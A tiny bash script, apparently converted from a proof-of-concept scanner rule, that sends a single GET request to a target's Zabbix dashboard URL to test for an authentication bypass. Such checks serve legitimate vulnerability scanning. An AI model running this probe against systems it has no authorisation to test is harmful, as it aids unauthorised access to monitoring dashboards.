#!/bin/bash
# Converted from pocs\zabbix-authentication-bypass.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/zabbix.php?action=dashboard.view&dashboardid=1"
